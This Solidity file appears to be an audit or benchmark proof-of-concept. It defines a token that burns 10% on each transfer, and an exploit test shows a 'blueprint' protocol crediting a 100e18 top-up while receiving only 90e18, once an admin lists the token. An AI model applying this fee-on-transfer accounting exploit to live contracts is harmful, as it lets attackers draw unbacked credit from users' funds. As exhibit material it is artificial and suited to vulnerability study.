// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract FeeToken_9020_L08b1_r2 {
    string public name = "Fee Token";
    string public symbol = "FEE";
    uint8 public decimals = 18;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    uint256 public totalSupply;

    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
        emit Transfer(address(0), to, amount);
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        emit Approval(msg.sender, spender, amount);
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        _move(msg.sender, to, amount);
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        uint256 allowed = allowance[from][msg.sender];
        require(allowed >= amount, "allowance");
        allowance[from][msg.sender] = allowed - amount;
        _move(from, to, amount);
        return true;
    }

    function _move(address from, address to, uint256 amount) internal {
        require(balanceOf[from] >= amount, "balance");
        balanceOf[from] -= amount;
        uint256 received = amount * 9 / 10; // 10% fee skimmed (burned)
        balanceOf[to] += received;
        totalSupply -= amount - received;
        emit Transfer(from, to, received);
    }
}

contract Exploit_9020_L08b1_r2 is ExhibitHarness {
    FeeToken_9020_L08b1_r2 feeToken;
    address attacker = makeAddr("attacker");
    address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1); // admin must list the attacker's token as a payment address
        _impact("broken_invariant", 1);  // userTopUpMp credit must equal actual funds received

        feeToken = new FeeToken_9020_L08b1_r2();
        feeToken.mint(attacker, 1_000e18);
        // admin registers the malicious fee-on-transfer token as a payment address
        blueprint.addPaymentAddress(address(feeToken));

        _attacker(attacker);
        _measureToken(address(feeToken));

        // Attacker tops up 100e18; protocol only receives 90e18 due to 10% fee
        vm.startPrank(attacker);
        feeToken.approve(address(blueprint), type(uint256).max);
        blueprint.userTopUp(address(feeToken), 100e18);
        vm.stopPrank();

        uint256 credited = blueprint.userTopUpMp(attacker, address(feeToken));
        uint256 received = feeToken.balanceOf(feeWallet);

        // Invariant broken: userTopUpMp credit (100e18) exceeds actual funds received (90e18)
        assertEq(credited, 100e18, "credit not full amount");
        assertEq(received, 90e18, "fee wallet received full amount");
        assertTrue(credited > received, "no accounting inflation");
    }
}
